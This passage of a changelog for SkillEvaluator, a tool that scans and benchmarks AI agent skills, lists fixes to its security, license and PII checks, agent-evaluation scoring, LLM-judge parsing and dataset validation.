  Findings name the file by its path inside the skill. Other subfolders are still
  not audited. **Existing runs can start to fail:** `tier1` and the GitHub Action,
  which run this audit by default, now fail for a skill whose `scripts/` or
  `tools/` requirements file has a version range or another unsupported line, or
  when pip-audit is not installed. They also fail when `scripts/` or `tools/` is a
  symlink, because a linked folder is not searched. Pin exact versions and use
  regular folders, or run `tier1 --skip dependency`.
- `compute_dimensions_deterministic` now averages each dimension's baseline
  over the baseline's own scored evaluators. It used to divide by the
  with-skill weights, so a baseline missing one source was understated and a
  with-skill arm missing one could give a baseline above 1.0, which skewed the
  dimension lift.
- The dimension judge now displays an unavailable composite lift as `N/A`.
  Passing `None` to `compute_dimensions` used to skip the judge even when
  individual evaluators had scores. A real zero still displays as `+0.00`.
- The standalone Harbor scorer now recognizes nested metrics when inferring
  the metric set. A nested security score of zero could previously be ignored,
  and rewards with all scores under `metrics` could fail to aggregate. Each
  reward is checked separately so a v1 declaration cannot hide a v2 score
  from another reward.
- When `validate` cannot stage a plugin because a file or the whole tree is
  too large, the `Plugin Tree Coverage` finding now names the file and the
  limit it hit (1 MiB per file or 8 MiB in total), and its fix hint says to
  make the file smaller, remove it, or validate a copy without it. The check
  still fails.
- `validate` on a plugin no longer ends the security scan `INCOMPLETE` when a
  bundled skill names a file it writes at run time, such as `output/notes.md`.
  It shows the same warning as for the skill on its own. The scan stays
  `INCOMPLETE` when that line, or a line with a path that SkillSpector rejects
  because it leaves the skill, names the plugin, its folder, or any file or
  folder of the plugin that the skill's own scan did not inspect. It also stays
  `INCOMPLETE` when the plugin holds a binary file, such as an image, outside
  its skills, or when a `SKILL.md` in the plugin root names a run-time output
  file too.
- After a call to the `bedrock` provider, the prompt that asks the model for
  Tier 3 fix suggestions no longer has ordinary words masked, such as
  `apt[REDACTED]s.txt` for `apt-packages.txt`. LiteLLM sets `TIKTOKEN_CACHE_DIR`
  to a folder in its own package, and that path was treated as a credential.
  Credentials in a URL that the variable holds are still masked.
- The Tier 3 dimension and insights judges now reject the entire reply if
  a JSON key repeats, a value is `NaN` or `Infinity`, a number overflows,
  or nesting exceeds 128 levels. The same rules now apply to bare JSON,
  fenced JSON and JSON surrounded by prose. Neither judge asks again.
  Invalid insights leave the report without LLM conclusions or
  recommendations. Invalid dimensions fall back to deterministic scores.
- Tier 1 now uses SkillSpector 2.14.0 for managed scans and new CI images.
  Older automatically discovered scanners fall back to the managed wheel.
  Linked Markdown guides can show literal code fences without making the scan
  incomplete. Tier 1 retains Critical findings even when the risk score is 50
  or lower and keeps scans that hit runtime or output limits incomplete.
  Previously passing skills may gain findings for Ruby or Go uploads or
  bundled settings that disable sandboxing. Version 3 baselines can match
  `detector_message`. Regenerate exact `--skillspector-baseline` fingerprints
  after upgrading. Older fingerprints are ignored and reported as
  `fingerprint_version_mismatch`.
- `doctor --tier 1` and `health-check --tier 1` mark a scanner they selected
  from next to SkillEvaluator's Python, unless an override selected it. For a
  too-old Bandit from `SKILLEVALUATOR_BANDIT_PATH`, the row now says to update
  it or unset the variable.
- `tier3 validate` warns when nested routing metadata disagrees with the
  skill or trigger setting used to score a case.
- Interrupted Docker and Kata Codex trials retain a bounded timeline of
  progress events in `codex.partial.jsonl` when available. It excludes
  prompts, commands, model text and tool output.
- Tier 3 dataset migration and bundle preparation now preserve Unicode line
  and paragraph separators (U+2028, U+2029 and U+0085) inside JSONL strings,
  matching single-skill dataset loading.
- The Tier 3 goal judge distinguishes cases that only require avoiding a
  skill from cases that also require a task result.

- The `openai-compatible` provider now honors `SKILL_EVAL_LLM_REASONING_MODEL`
  on Vertex AI OpenAPI with Google Application Default Credentials (ADC).
  When you switch from an API key to ADC, reasoning requests keep the same
  token budget and omit custom `temperature`.

- With `--block-on-agent-eval`, the verdict panel under the compact view names
  a Tier 3 run that could not start, as without an LLM provider, one that
  failed before anything was scored or whose results could not be read, and one
  whose budget denied every attempt: `Changes required: AGENT_EVAL didn't run in
  Tier 3`, or `Incomplete: AGENT_EVAL didn't run in Tier 3` for the budget,
  with the `fix` row. They used to read `validation failed` with no `fix` row.
  When another tier fails too, the headline counts both, such as
  `Tier 1: 1 failed · Tier 3: 1 failed`. The Tier 3 block now gives the budget
  limit that stopped the run instead of `Prerequisite unavailable`, also where
  Tier 3 is advisory, and a long skip reason wraps under its own column. Exit
  codes and report files do not change.
- Script lint reports the number and paths of Python scripts skipped due to
  syntax errors, including when other scripts have lint findings. The check
  remains advisory.
- When the NeMo Gym worker check for native task skills fails with `hermes` or
  `pi`, the error names only the agents it could not verify and why: the
  worker's Python was not found or cannot import `nemo_gym`, the worker has no
  task skill staging helper, or the worker does not declare support for that
  agent. It used to name every selected agent with no cause.
- When access to the output provenance key is denied, the error now explains
  how to restore access and keep earlier output markers verifiable. A denied
  read could previously look like a key that changed while it was being read.
- `skillevaluator tier3 evaluate --backend nemo-gym` reports both a bad
  `SKILL_EVAL_NEMO_GYM_TIMEOUT_S` and a bad `SKILL_EVAL_NEMO_GYM_TASK_SKILLS`
  in one error, as `skillevaluator tier3` already does, instead of only the
  first.
- Context deduplication counts Markdown lines the way its Markdown parser does.
  A form feed, vertical tab or Unicode line separator inside a line counted as
  a line break, so every later section was reported one line late and a
  heading just above a fenced code block could be folded into the section
  before it. Only spaces and tabs separate heading markers from titles.
  Preambles and paragraphs now count lone carriage returns, and oversized
  Markdown sections, shell functions and shell comment blocks use the same
  line breaks when reporting ranges.
- When a Tier 3 judge runs out of its time budget, the result summary says
  how to raise `SKILL_EVAL_LLM_JUDGE_BUDGET_SEC` and size the verifier timeout
  with `--timeout-multiplier`. The generated-task example uses the default
  verifier timeout. Native tasks use their configured verifier timeout.
- A Tier 3 write body longer than 1,800 characters, and a result of a write
  longer than 500, is now masked for credentials before it is cut for the
  judges, as a long tool result already was. The cut keeps the beginning and
  the end, and `judge_attempts.json` was masked after it, so the end of a value
  whose name or key header fell in the dropped middle stayed there in clear,
  and a key block whose END line was dropped hid the rest of the saved prompt.
  A body over 1,000,000 characters keeps only its beginning. The behavior
  judge's file changes and tool history are also masked before its budget cuts
  them a second time, which left the end of a value from a short write there.
- Tier 3 now recognizes a shell command continued with a backslash and LF
  when awarding script execution and `SKILL.md` activation credit. A script
  after a continued heredoc header is checked separately. A backslash
  before CRLF does not join commands for scoring. Destructive-command
  checks also flag commands split across continued lines.
- Tier 3 routing credits a Read tool read of the expected skill's SKILL.md
  when the folder name differs only in case, such as `PDF-Tools` for
  `pdf-tools`, as it already did for shell reads and the Skill tool. It used
  to report `Agent read wrong skill(s)` with routing 0.0 while activation
  scored 1.0.
- The Tier 3 `How to improve` list reports a sandbox tool or dependency error
  only when the error, after any `bash:`-style prefixes or status symbols,
  starts a line of tool output. A tool result that is itself JSON is read from
  its values. Error text in a Markdown table row, inline code, double-quoted
  prose, a JSON example or a numbered read-tool line, such as a SKILL.md
  troubleshooting row the agent only read, no longer counts. The environment
  advice, and the instructions the LLM gets when it writes these fixes, now
  name `scripts/requirements.txt` and `scripts/apt-packages.txt`, which are
  installed only when the skill has no custom `evals/environment/Dockerfile`.

- The dataset sufficiency check no longer says "pass-rate interval ±0.20 is
  wider than ±0.20". A failing half-width that rounds to 0.20, such as
  0.200000001, now prints as ±0.21, so it always reads above the 0.20 limit;
  other widths still print rounded to the nearest hundredth. A saved pass-rate
  interval whose bounds are not numbers with `0 <= lower <= upper <= 1` (for
  example NaN, 1e308 or a lower bound above the upper bound) now marks
  pass-rate reliability as unavailable and keeps the result provisional,
  instead of printing "±nan" or counting a reversed interval as met.
- `tier3 validate` reports an error for a case that gives both names of a
  field different values: `prompt` and `question`, `expected_output` and
  `ground_truth`, or `assertions` and `expected_behavior`. The agent and the
  built-in grader get the legacy name, while other readers, such as a custom
  grader, may use the agentskills.io name, so such a case passed although the
  two could disagree. Values are compared as written, as `migrate-dataset`
  compares them before it refuses such a case: `true` and `1` differ, and so
  do two different blank values, or assertion lists that differ only in an
  `n/a` item, although the run reads those the same way. `init-harbor-task`,
  `tier3 PATH` and `tier3 interact` already refused most such cases in an
  agentskills.io dataset. The same check runs in the Tier 3 step of
  `validate PATH`, in CI's strict dataset preflight, in `tier3 PATH`,
  `tier3 interact` and `tier3 accept-traces`, so these now stop on such a
  case: `validate PATH` no longer starts the Tier 3 run, the CI Tier 3 row
  becomes `incomplete`, and `accept-traces` exits 1. A repository with such a
  case committed sees this after upgrading. Keep one of the two keys; the run
  has been using the legacy one, so keeping it leaves results as they were.

- All-tier CI comments on pull and merge requests now list selected skills
  even when no tier retained a result. Skills outside a tier's selection
  show `Not selected for this tier` in that tier's column.

- The Tier 1 license check identifies the Creative Commons Attribution 4.0
  licenses from a license file, by their legal code or their summary. Before, it
  usually read their legal code as `CC0-1.0`, so a skill with a blocked
  license such as CC BY-NC 4.0 passed, and a skill that declared `CC-BY-4.0`
  and shipped its text failed. Skills that ship a NonCommercial or NoDerivatives
  text now fail, and CC BY-SA 4.0 is reported for manual review. The CC0 legal
  code is now recognized too. Only the 4.0 texts are identified: an older
  NonCommercial, NoDerivatives or ShareAlike text that mentions the public
  domain could pass as `CC0-1.0`, and is now reported as a license file that
  could not be identified.

- Bundle reports now use the full startup hook command to estimate how much
  context its output consumes. A long hook can now trigger the
  `context_cost_high` warning and lower the report-only quality score.
  The validation verdict is unchanged.

- A license file that has the text of another license and only mentions CC0,
  such as an MIT file with `Icons: CC0 1.0 Universal (public domain).`, is no
  longer read as `CC0-1.0` too. It used to fail the Tier 1 license check with
  `License 'MIT' conflicts with LICENSE license 'CC0-1.0'`. A short CC0 notice
  on its own is still identified, and so is the CC0 legal code or summary next
  to another license.

- The `unicode` check no longer reports the flag emoji of England, Scotland and
  Wales as hidden text. Unicode spells these three flags with Tag characters, so
  one flag in a skill failed Tier 1 with a CRITICAL `ascii_smuggling_payload`
  finding such as `'gbeng'`. Any other text in Tag characters is still reported,
  including text placed inside, before or after a flag.
- The Tier 1 security check no longer treats input fixtures in `evals/files/`
  as part of the agent. A finding in a fixture in a folder named `agents/`,
  `resources/` or `scripts/`, in a `.py` or `.sh` fixture, or in one whose file
  name `SKILL.md` mentions, failed the skill. A bare file name no longer reaches
  a fixture; name it by its `evals/` path to keep its findings. A `.py` or `.sh`
  fixture that the skill does not name no longer makes the files it names part
  of the agent. Supply-chain, malware and artifact-integrity findings still
  block in any fixture. The JSON report counts the suppressed issues under
  `eval_input`.

- The Tier 1 schema check accepts `allowed-tools` as a YAML list of strings, a
  form Claude Code documents. A list used to fail with `Input should be a valid
  string`, which also stopped the later schema checks for that skill.
- The Tier 1 license check treats an empty `license:` field in the frontmatter
  as a missing one. It used to read the blank field as a license named `None`,
  so a skill with an MIT `LICENSE` file was sent to manual review and one with a
  blocked `GPL-3.0-only` SPDX header in its scripts passed.

- The PII check no longer reports the SSH login of a Git remote as an email
  address. `git clone git@github.com:acme/repo.git` in a skill was a HIGH
  `emails` finding and failed the check. `git@<host>:<path>` is accepted on any
  host, and `git@github.com`, `git@gitlab.com` and `git@bitbucket.org` also
  without a path, with a subdomain or with an SSH host alias such as
  `git@github.com-work`. Other `git@` addresses are still reported. Only the
  first address on a line is reported, so an email address after a Git remote
  that used to be hidden is reported now. `tier3 import-traces` keeps such a
  remote too, instead of writing `[redacted-pii]:acme/repo.git`. A
  `--pii-waivers` entry for a Git remote now matches no finding, so it is
  reported as a LOW `stale-pii-waiver` and can be removed.

- The PII check no longer reports a Google Cloud service account as an email
  address. `my-sa@my-project.iam.gserviceaccount.com` or
  `PROJECT_NUMBER-compute@developer.gserviceaccount.com` in a skill was a HIGH
  `emails` finding and failed the check, although it is the login of a workload
  and not of a person. Look-alike domains such as
  `gserviceaccount.com.company.com` are still reported, and so is the private key
  in a service account key file. Only the first address on a line is reported, so
  an email address after a service account that used to be hidden is reported now.
  `tier3 import-traces` keeps service accounts too, instead of writing
  `[redacted-pii]`. A `--pii-waivers` entry for a service account now matches no
  finding, so it is reported as a LOW `stale-pii-waiver` and can be removed.

- The PII check no longer reports a no-reply address as an email address. A skill
  that tells the agent to end a commit message with
  `Co-Authored-By: Claude <noreply@anthropic.com>` had a HIGH `emails` finding and
  failed the check. `noreply@`, `no-reply@` and `donotreply@` on any domain and
  GitHub's private commit addresses under `users.noreply.github.com` are no longer
  reported. An address with a longer name, such as `jane-noreply@company.com`, still
  is. Only the first address on a line is reported, so an email address after a
  no-reply address that used to be hidden is reported now. `tier3 import-traces`
  keeps no-reply addresses too, instead of writing `[redacted-pii]`. A
  `--pii-waivers` entry for one now matches no finding, so it is reported as a LOW
  `stale-pii-waiver` and can be removed.

- The PII check no longer reports a macOS or Windows home folder whose user name is
  a placeholder. `/Users/<user>/`, `/Users/$USER/`, `/Users/*/`, `/Users/.../`,
  `C:\Users\<username>` or `C:\Users\%USERNAME%` in a skill was a HIGH
  `personal_paths` finding and failed the check. A name next to a placeholder, such
  as `/Users/**alice**/`, a fallback value, such as `/Users/${USER:-alice}/`, a path
  with a `..` segment later on its line, such as `/Users/$USER/../alice/`, and a word
  such as `/Users/yourname/` are still reported. Only the first path on a line is reported, so a personal path after a
  placeholder that used to be hidden is reported now. A `--pii-waivers` entry for a
  placeholder now matches no finding, so it is reported as a LOW `stale-pii-waiver`
  and can be removed.

- The PII check now reports a password in a `mongodb+srv://` or `rediss://`
  URL, in a URL that names a driver, such as `postgresql+psycopg2://`, in a
  Redis URL without a user name and in a Unix socket URL without a host, so a
  skill with such a password that passed before now fails. It no longer
  reports a database URL whose password is only a variable, such as
  `$DB_PASSWORD`, `$db_password`, `${DB_PASSWORD}`, `{password}`,
  `{{ .Values.password }}`, `%(password)s` or `<password>`, which failed the
  skill as a CRITICAL. A `$name` that is not all upper case is skipped only
  when it starts with a lower-case letter or `_` and has a word such as `pass`
  and no digit, because a password can start with `$`. A password that is
  partly literal, such as `${DB_PASSWORD:-secret}`, is still reported.
- The PII check reports a JDBC URL for its password, no longer for its address.
  `jdbc:postgresql://localhost:5432/app` holds no secret and passes now. A literal
  password or token in the URL (`?user=app&password=...`, `;accessToken=...`) is
  reported, also when the URL has no port and passed before, and so is a password
  after the URL on the same line, such as `-password=...`, `"password": "..."` or
  `getConnection("jdbc:...", "app", "...")`. Variables are skipped as in other
  database URLs, and so are code such as `password=password` and text such as
  `password: see Vault`.
- The PII check no longer reports a short signed number as an international phone
  number. Four digits after a `+` were enough, so a percentage such as
  `+49.53%`, a count such as `+1700`, a UTC offset such as `+0530` and a code
  point such as `U+2014` were MEDIUM `phone_numbers` findings. A phone number
  now needs a country calling code, which never starts with 0, and at least
  seven digits with that code, as in `+683 4002`. This applies in every scanned
  file, also to `+3477` and `+1.2345` in a `.csv` or `.tsv`. Only the first phone
  number on a line is reported, so one that such a value used to hide is
  reported now. `tier3 import-traces` keeps these values too, instead of writing
  `[redacted-pii]`. A `--pii-waivers` entry for one now matches no finding, so it
  is reported as a LOW `stale-pii-waiver` and can be removed. A `(0)` trunk
  prefix does not end a number early, and neither does a `/` or a spaced `-`
  after an area code that is set apart from the country code, so
  `+33 (0)6 12 34 56 78`, `+49 30/1234567` and `+49 30 - 1234567` are still
  reported. With no separator after the country code, `+4930/1234567` and
  `+4930 - 1234567` have the form of `U+2028/2029`: they are no longer reported,
  and `tier3 import-traces` leaves them as they are.

- `create-eval-dataset` keeps a wrapped `EVAL.md` list item whole in template
  generation: a line indented deeper than the line that began a hint continues
  it, so a long question is no longer cut off as the test prompt, and its second
  half no longer becomes a prompt of its own in `--full` mode. HTML comments in
  `EVAL.md` are skipped instead of read as questions or behaviors.

- Tier 3 reads an eval dataset that starts with a UTF-8 byte order mark.
  `json.loads` rejects the mark, so `tier3 validate`, dataset loading,
  `tier3 migrate-dataset` and `tier3 accept-traces` failed with
  `Unexpected UTF-8 BOM` for a JSON or JSONL file saved that way. YAML
  datasets already loaded.
- `tier3 evaluate PATH` now applies the dataset checks of `skillevaluator
  tier3 PATH` before it generates any task, and stops with the error instead
  of running the dataset. It checks a private snapshot before any prompt. On
  both backends, the runner checks its own snapshot again before it builds
  tasks, so an edit made in between is caught. The source checked is the one
  the run selects: the dataset, including `evals/dataset.json` and
  `evals/dataset.jsonl`, or a native `evals/harbor/` task. The whole dataset
  is checked, also when `--case`, `--max-cases` or `--rerun-failed` runs part
  of it.

  These datasets ran before and now stop the command: a blank `prompt`,
  different `prompt` and `question` text, `assertions` that are not a list, an
  `expected_skill` that is only whitespace or an empty value such as `0` or
  `[]`, no `expected_output`, and an `expected_output` that differs from
  `ground_truth`. Other `expected_skill` values that are not text already
  stopped the run, and now do so earlier with a clearer message. `tier3
  validate` passes some of these, so a passing `tier3 validate` no longer
  means the run starts. An `expected_output` that is a string, a number, a
  boolean or `null` still runs, as `tier3 validate` allows; a blank or `null`
  one leaves goal accuracy unavailable.

  A native task now has to pass `tier3 validate --harbor-contract`, except
  that a missing `evals/harbor/dataset.toml` is still written for you. So a
  directory under `evals/harbor/` without a `task.toml`, a `dataset.toml` that
  does not parse, and a `tests/grader.py` that does not compile now stop the
  command. A dataset beside a native task is not checked.
  [Command reference](docs/cli-reference.mdx#tier3-evaluate)
- LLM insights no longer drop a conclusion or recommendation that quotes a
  decimal score when case ids are integers. A score such as `0.2` used to count
  as naming case `2`, so a claim citing only case `1` was discarded as
  ungrounded. Part of a dotted case id such as `v1.2`, `eval.2`, `eval.x` or
  `eval-no.2`, a score written as `.2`, and an id inside a longer known id,
  such as `1` in `suite/1`, no longer count as a separate case either. A
  `Case No.2` label still names case `2`.
- The Tier 3 dimension and insights judges accept a reply with a line of text
  before its fenced JSON object, as the rubric judge and the duplicate check
  already do for models without structured output. Such a reply used to be
  rejected, so the report used the deterministic dimensions and lost every LLM
  conclusion and recommendation. A reply is rejected when it holds more than
  one JSON answer (an object or a list of objects), when a bracket in it never
  closes, or when a bracketed span that is not itself an answer holds a `{`,
  such as `[Final answer: {...}]` or `["final", {...}]`, because the last two
  can hide a second answer. That now includes a fenced answer followed by text
  with another JSON object, an unclosed bracket or a bracketed note that holds
  a `{`, such as `Note [see {x}].`, which used to be read from the fence alone.

- Tier 1 dependency vulnerability audits now strip a leading UTF-8 byte order
  mark when reading `requirements*.txt` files, matching `pip` and Tier 1
  hygiene checks. A BOM-prefixed requirements file no longer drops the first
  line's pin or marks `pip-audit` incomplete when line 1 starts with a pin,
  blank line, or comment.
- Tier 1 on Windows reads Gitleaks, Semgrep, Grype, Trivy and
  `--claude-validate` output as UTF-8. It was read in the system code page,
  which garbled non-ASCII file names. On Chinese and Japanese Windows the
  report could stop being valid JSON, and all its findings were lost. For files
  with non-ASCII names, the `occurrence_id` of findings from Gitleaks, Semgrep
  and `--claude-validate` changes once, and so does the `finding_id` of those
  from Gitleaks and `--claude-validate`, whose text names the file.
- Tier 3 accepts a custom Dockerfile that declares `ARG` instructions before
  its first `FROM`, as Docker allows. `tier3 validate` reported that the
  Dockerfile must start with a FROM instruction, generated tasks dropped it for
  the default image, and native Harbor tasks failed to stage. A continued or
  heredoc `ARG` before `FROM`, including one continued with the Dockerfile's
  active escape character, is still refused, now with an error that says each
  such `ARG` must be on one line. A later `FROM` that names an earlier stage
  through a global `ARG` keeps that stage's `USER`. An `ARG` that declares
  several names, such as `ARG A B` or `ARG A=1 B=2`, now sets each of them as
  Docker does; staging used to stop on the first form and read the second as
  one value for `A`.

- The requirements audit no longer warns `Unpinned: https` or `Unpinned: git` for
  a line that is only an archive or VCS URL. It treats the line as a direct
  reference, as it already does for `name @ URL`.
- Tier 1 retains Bandit and Semgrep findings with missing, blank or non-text
  severity and marks the scan incomplete once per tool. Bandit counts these
  findings as medium. Saved reports use null for unavailable line numbers.
  A single CWE or OWASP reference from Semgrep is shown in full.
- The Tier 1 code check runs Bandit on Python in `.pyw` files and in files
  without an extension whose `#!` line names Python, such as
  `#!/usr/bin/env python3`. A skill whose only Python was in such a file was
  reported as having no code files, and a script without an extension next to
  a `.py` file was never read, so `shell=True` or `pickle.loads` in it passed
  the check. The scripts are found as the PII check finds them and are given
  to Bandit by name, so a skill that ships them can now fail Tier 1. When
  Bandit cannot read or parse a file, such as a script in Python 2, the scan
  error now names it. Bandit is no longer given a `.py` or `.pyw` symlink
  whose target is outside the skill.

- The api-caller reference skill's `parse_openapi.py` lists the declared
  `type` of a Swagger 2.0 path, query, header or form parameter, such as
  `integer` for a `petId` path parameter. Swagger 2.0 puts `type` on the
  parameter rather than under `schema`, so each such parameter was listed
  as `string`.
- The calculator reference skill prints up to 15 significant digits of an
  arithmetic or percentage result instead of 6. `1234567.5` gave
  `Result: 1.23457e+06` and `15% of 12345678` gave `Result: 1.85185e+06`; they
  now give `1234567.5` and `1851851.7`. Decimal arithmetic prints the exact
  value where it can be checked, so `1000.1 - 1000` still gives `0.1`, and
  `1 % 0.1` gives `0` instead of `0.1`. An arithmetic result of 1e15 or more
  that is not whole prints in full, so its units are not lost.
- The calculator reference skill prints a decimal result of 1e16 or more that
  was rounded along the way in its shortest round-trip form, such as
  `Result: 1e+23`. It printed the float's binary value instead, so `1e23` gave
  `99999999999999991611392` and `12345678901234567890 / 10` gave
  `1234567890123456768`. A result that is exact, such as `2**64 / 2`,
  `0x8000000000000000 / 1` or `10**18 / 2`, still prints every digit, and
  whole-number arithmetic such as `10**23` is unchanged. An expression with a
  fractional power, such as `4**0.5 * 1e20`, or one too long or too large to
  check exactly, such as a sum of about 1,000 terms, prints in exponent form
  even when its result is exact.

- The task-list reference skill no longer rewrites its state file for `list`
  or `next`. Those commands only read the list, so they keep notes that the
  state parser does not load, and they no longer create `todo.md` when no
  task list exists yet.
- The `accuracy` and `goal_accuracy` judges get the most recent tool results
  that fit their evidence budget. Their six and twelve most recent results went
  in together or not at all, so with the default budgets the judge got none of
  them once those results averaged more than about 1,320 characters for
  `accuracy` or 990 for `goal_accuracy`, and at smaller sizes when a long final
  response or file changes took part of the budget. The goal judge, which
  decides the attempt, then graded the agent's final response alone, and the
  `omitted` record said that older tool results were dropped. The most recent
  results that fit now go in, under a section title that says older ones were
  left out. `truncated` stays `true`, `incomplete_sections` lists
  `tool results`, and a new `tool_results_included` key in both judges'
  `omitted` record counts the tool results that went in. A final
  response longer than the budget was clipped to leave room for the file
  changes alone when those were shorter than the tool results, so no tool
  result went in. Room is now left for the newest one as well when both fit
  in half the budget, and the final response is clipped that much more. The
  verified facts at the head of both bundles now take their room from the
  same budget, as they already did for `behavior_check`, so when facts are
  present a final response, file changes or tool results that went in whole
  before can be shortened, and the `omitted` record reports it.

- Tier 3 `command_succeeded` now preserves quoting when checking a sequence
  of shell commands. A script name printed by `echo` can no longer take credit
  for a successful exit. Quoted paths, arguments and environment values
  with spaces no longer hide a successful run. This can change the
  `behavior_check` average.
- Tier 3 `command_succeeded` no longer credits a script with shell success
  when `||` could have skipped it. When `!` negates the script's pipeline,
  the check no longer uses the shell exit code to mark that run as passed
  or failed. Without other evidence, the check is excluded from the
  `behavior_check` mean.
- Tier 3 routing, and activation through its SKILL.md path or name match, no
  longer credit a shell read (`cat`, `sed`, `head`) of another skill's
  SKILL.md because its text mentions the expected skill. Such a read scored
  routing 1.0 where the Read tool scored 0. The skill folder now comes from
  the operand the read verb reads, also when it is quoted, piped, redirected,
  chained, relative to an earlier `cd` or printed after another command's
  output, such as `ls skills && cat skills/other/SKILL.md`, so these reads of
  another skill also count as a wrong skill. A path in a shell comment is not
  a read, and a `cd` in a pipeline or in the background does not move later
  reads. When that folder is not the expected skill, the output counts only if
  the root `name` in its frontmatter is, and that name identifies a read
  without a folder, such as `cat ./SKILL.md`. A read after `||` that runs only
  when an earlier read fails is not counted as a second file. The frontmatter
  `name` then shows which read ran, even when the earlier read names the
  expected skill or printed an error first. When the output shows no name, the
  earlier read is scored as if it ran alone. The frontmatter is found as the
  SKILL.md reader finds it: a byte order mark may lead it, and only a delimiter
  at column zero opens or closes it. After another command's output, or when a
  `||` fallback was left out, the first delimiter opens it, after any empty
  block such as an echoed `---`. A block with text but no root `name` there,
  such as a body rule, is not the frontmatter, and the output then shows no
  name. Otherwise only a `---` on the output's first line opens it, so a `sed`
  range that starts on a `---` line is read as frontmatter, and a closed block
  without a root `name` leaves a literal folder to decide. After other output, a
  read that may start past the frontmatter, such as a `sed` range past line 1,
  `tail`, `awk`, or a read piped into a filter such as `grep`, takes no name
  from a block whose `---` comes first in a Markdown code fence, such as a
  fenced YAML example, and then shows no name, unless the command line itself
  holds a fence. A fence with other text before that `---` hides nothing. A read
  from the file's first line starts with its frontmatter, so code fences do not
  count for it, and one that another command's output leaves open does not hide
  that frontmatter. The reads taken to start there are `cat`, `head`, `nl` and
  `less`; `more` and `bat` unless an option starts them past line 1, such as
  `more +10` or `bat -r 10:80`; `sed` whose script starts by printing line 1
  (`p`, `1p`, `1,80p`), or that has no options and only substitutes, such as
  `sed 's/\r$//'`; and each of these piped only into such reads. Before a
  left-out `||` fallback, code fences do not count when the first read or the
  fallback is one of them. Other output of one file that shows no frontmatter
  name, such as most `sed` ranges past it, and a path whose skill folder the
  shell expands, such as a glob, still count by a mention. Activation still
  gives its documented partial credit when the output cites the expected skill's
  SKILL.md.

- `--backend nemo-gym` now reads `evals/` from one private snapshot for the
  whole run, as the Harbor backend does. Before, the tasks of each agent and
  arm were built from the live folder in turn, so a dataset edited while the
  run was starting could give the with-skill and baseline arms different
  cases. A skill that changes while the snapshot is made stops the run.

- When a dataset is empty or its configuration is invalid, `tier3 PATH` and
  `tier3 interact` now point to the original file under `evals/` in the
  error message. The temporary copy used for validation is already gone
  when the command exits.
- `skillevaluator tier3 validate`, `skillevaluator tier3 PATH`,
  `tier3 evaluate`, the Tier 3 step of `validate` for a skill and CI's dataset
  preflight report a `should_trigger` that is not `true` or `false` as an
  error. A truthy value such as the string `"false"` from quoted YAML used to
  be scored as a positive case, so the dataset summary counted no negative
  cases, and `null` was scored as a negative case. Datasets that use `0` or
  `1`, which used to work, need `false` or `true` instead. Bundle runs
  (`tier3 evaluate-plugin`, and `validate` on a bundle) do not run this check.
- The schema check no longer reports conventional license and attribution files
  in the skill root, such as `LICENSE.txt`, `COPYING` or `NOTICE`, as
  unexpected files.
- The Tier 1 license check now identifies a `LICENSE` file that is the MIT-0,
  0BSD or Zlib text. All three are allowed licenses, but a 0BSD or Zlib file was
  rejected as unidentified and an MIT-0 file was read as MIT, which conflicted
  with `license: MIT-0` in `SKILL.md`. An MIT-0 file next to `license: MIT` is
  now reported as a conflict; change the field to `MIT-0`.

- Tier 3 history now skips unconfirmed lifts when calculating the next change in Skill Lift
  and explains blank or invalid execution statuses.

- Tier 3 now admits attempts whose projected cost exactly fits `--max-cost-usd`.
  Adding repeated decimal costs could previously stop a run early, for example
  after 99 one-cent attempts on a one-dollar budget. Charges worked out from the
  price file and costs the provider reports, including one reported in several
  trajectory segments, are now added exactly. A run whose costs add up to
  exactly the limit, such as $0.10 and $0.20 under $0.30, is no longer reported
  as "Budget overrun observed".
- With the `openai` LLM provider, `OPENAI_API_KEY` and `SKILL_EVAL_LLM_API_KEY`
  are stripped of surrounding whitespace, as every other provider key already
  is, and a blank `OPENAI_API_KEY` no longer hides a set
  `SKILL_EVAL_LLM_API_KEY`. A key with a trailing space or newline used to fail
  every LLM call with `LLM connection failed` while embeddings with the same
  key worked.
- In a bundle run, Tier 3 routing ignores calls that open the generated
  `plugin-<bundle>` skill by name, unless the case expects it: the other calls
  score as if they were the whole run. Opening that skill used to score 0 even
  when the agent went on to the right one. A read such as
  `sed -n '5,40p' plugin-<bundle>/SKILL.md`, which shows only its list of skills,
  used to score 1.0, and now scores 0. When the grader can see that a command may
  have read another skill, as in `(cd x && cat SKILL.md)` or
  `cat x/SKILL.md || tail y/SKILL.md`, the command scores as before. The routing
  details list the ignored calls. A bundle run, in any loading mode, now stops
  before any trial when a skill in the bundle has that name as its folder or
  frontmatter `name`: rename that skill.

- The Tier 1 secrets scan no longer crashes when a Gitleaks finding has `null`
  or non-string `Tags`, `RuleID`, `File`, `Description`, or `StartLine`; it
  still reports the finding and records invalid or non-positive line numbers
  as `null` so saved reports round-trip cleanly.

- `harbor.runtime_env` and its `passthrough_env` alias reject a variable name
  that ends in a newline.

- `create-eval-dataset` now lists a skill's scripts by name, `scripts/` first
  and then `tools/`. They were listed in file system order, so the same skill
  could get a different `expected_script` and a different script list in the
  generation prompt on another machine.

- The Tier 1 quality check now reads a lib-based skill's Python package in name
  order: the first package when there are several, and the first three modules
  in `Lib modules may lack error handling`. They came in the file system's
  listing order, so the score, the named files and the `finding_id` could
  differ between machines. On some machines they change once for such skills.

- The Tier 1 quality check now accepts the plural terms `templates`, `assets`,
  `designs`, `styles` and `resources` as documentation of a skill's resources.
  Only the singular words counted, so a skill that named a file such as
  `assets/logo.png` could lose 10 points (5 for a lib-based skill) for lacking
  that documentation. The packaged `quality_config` digest changes once; existing
  custom configurations keep their digest, and a custom `terms` list is not changed.

- `tier3 validate` no longer warns that an eval case grades skill use when its
  text says that the agent does not use the skill and joins two actions with
  `or`, as in "does not load or follow the `<name>` skill", or uses `trigger`,
  `reference`, `recommend`, `select` or `mention`, as in "did not trigger the
  `<name>` skill". The no-skill baseline meets such text. The warning failed
  `--strict`. `create-eval-dataset` and the autopilot starter case use the same
  check.

- The Tier 1 license check now fails a skill when any SPDX header it reads names
  a blocked license. It used only the most common header, so one `GPL-3.0-only`
  file beside two `Apache-2.0` files passed, and with one file of each the
  result depended on the file system's listing order. Headers are still read
  only when neither the frontmatter nor a license file gives a license.

- The Tier 1 license check now fails a skill whose frontmatter names a blocked
  license beside a pointer to a file, such as `GPL-3.0-only, see LICENSE.txt` or
  `Proprietary. LICENSE.txt has complete terms`. Only the file was judged, so
  the skill passed when the file was missing or had an allowed license.

### Documentation

- The `openai-compatible` provider recipes in Configuration also unset
